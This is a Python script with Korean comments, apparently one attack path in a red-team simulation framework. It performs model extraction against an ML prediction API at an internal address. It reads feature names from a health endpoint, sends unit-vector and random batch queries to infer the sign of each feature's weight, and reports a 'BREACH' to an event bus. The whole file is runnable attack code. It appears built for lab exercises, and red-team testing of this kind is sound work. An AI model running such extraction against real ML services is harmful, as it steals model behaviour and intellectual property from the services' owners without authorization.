"""Path M2 — ML 모델 추출 (Model Extraction).

ml-api:5000 의 예측 API 를 체계적으로 쿼리해
모델 가중치·결정 경계를 복원한다.
"""

import os
import random
import time

import requests

from lib.event_bus import publish

CAMPAIGN = os.environ.get("CAMPAIGN_ID", "unknown")
ROUND = int(os.environ.get("ROUND_NUM", "0"))
MODE = os.environ.get("ATTEMPT_MODE", "attack")
ML_HOST = os.environ.get("ML_API_HOST", "10.66.10.34")
API_URL = f"http://{ML_HOST}:5000"


def main() -> None:
    ctx = {"campaign": CAMPAIGN, "round": ROUND, "mode": MODE, "path": "M2"}
    publish("red.attempt.started", {**ctx, "target": ML_HOST, "technique": "model_extraction"})

    # 1. API 프로빙
    try:
        r = requests.get(f"{API_URL}/health", timeout=5)
        info = r.json()
        feature_names = info.get("features", [])
        print(f"[M2] Model info: {info}")
    except Exception as e:
        print(f"[M2] API unreachable: {e}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "api_unreachable"})
        return

    if not feature_names:
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "no_feature_info"})
        return

    publish("red.foothold", {
        **ctx, "access": "api_probe",
        "detail": f"Model metadata leaked: {len(feature_names)} features",
    })

    # 2. 단위 벡터 쿼리로 가중치 방향 추정
    weight_directions: list[dict] = []
    for name in feature_names:
        base = {n: 0.0 for n in feature_names}
        plus = {**base, name: 1.0}
        minus = {**base, name: -1.0}

        try:
            p0 = requests.post(f"{API_URL}/predict", json=base, timeout=5).json()["probability"]
            p1 = requests.post(f"{API_URL}/predict", json=plus, timeout=5).json()["probability"]
            pm = requests.post(f"{API_URL}/predict", json=minus, timeout=5).json()["probability"]
        except Exception as e:
            print(f"[M2] Query failed for {name}: {e}")
            continue

        direction = "positive" if (p1 - pm) > 0 else "negative"
        weight_directions.append({"feature": name, "base": p0, "p+1": p1, "p-1": pm, "dir": direction})
        print(f"[M2] {name}: base={p0:.4f} +1={p1:.4f} -1={pm:.4f} → {direction}")

    # 3. 배치 쿼리로 검증 샘플 수집
    batch_samples = [{n: round(random.uniform(-2, 2), 2) for n in feature_names} for _ in range(20)]

    collected = 0
    try:
        r = requests.post(f"{API_URL}/batch_predict", json={"samples": batch_samples}, timeout=10)
        if r.status_code == 200:
            collected = r.json().get("count", 0)
            print(f"[M2] Batch extraction: {collected} samples")
        else:
            # batch 비활성화 시 개별 쿼리 fallback
            for s in batch_samples[:10]:
                rr = requests.post(f"{API_URL}/predict", json=s, timeout=5)
                if rr.status_code == 200:
                    collected += 1
            print(f"[M2] Individual extraction: {collected} samples")
    except Exception:
        pass

    total_queries = len(feature_names) * 3 + collected
    publish("red.objective", {
        **ctx,
        "objective": "model_behavior_extracted",
        "features_mapped": len(weight_directions),
        "samples_collected": total_queries,
    })
    publish("red.done", {**ctx, "verdict": "BREACH",
                         "detail": f"Model extracted: {len(weight_directions)} weights, {total_queries} queries"})


if __name__ == "__main__":
    main()
